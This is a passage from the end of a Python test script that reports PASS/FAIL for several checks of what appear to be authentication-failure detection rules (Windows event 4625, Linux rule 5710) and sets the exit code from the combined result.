        f"Zero-Regression Suite C = {'PASS' if reg_ok else 'FAIL'} | "
        f"Win Unauth 4625 = {'PASS' if unauth_ok else 'FAIL'} | "
        f"Linux 5710 & Bucket = {'PASS' if linux_bucket_ok else 'FAIL'} | "
        f"PrivStaff Tolerance = {'PASS' if priv_ok else 'FAIL'} | "
        f"Dynamic Prod Users = {'PASS' if dyn_ok else 'FAIL'}"
    )

    overall_ok = (
        cfg_ok
        and fp_fails == 0
        and tp_passes == len(suite_b)
        and reg_ok
        and unauth_ok
        and linux_bucket_ok
        and priv_ok
        and dyn_ok
    )
    return 0 if overall_ok else 1


if __name__ == "__main__":
    raise SystemExit(main())
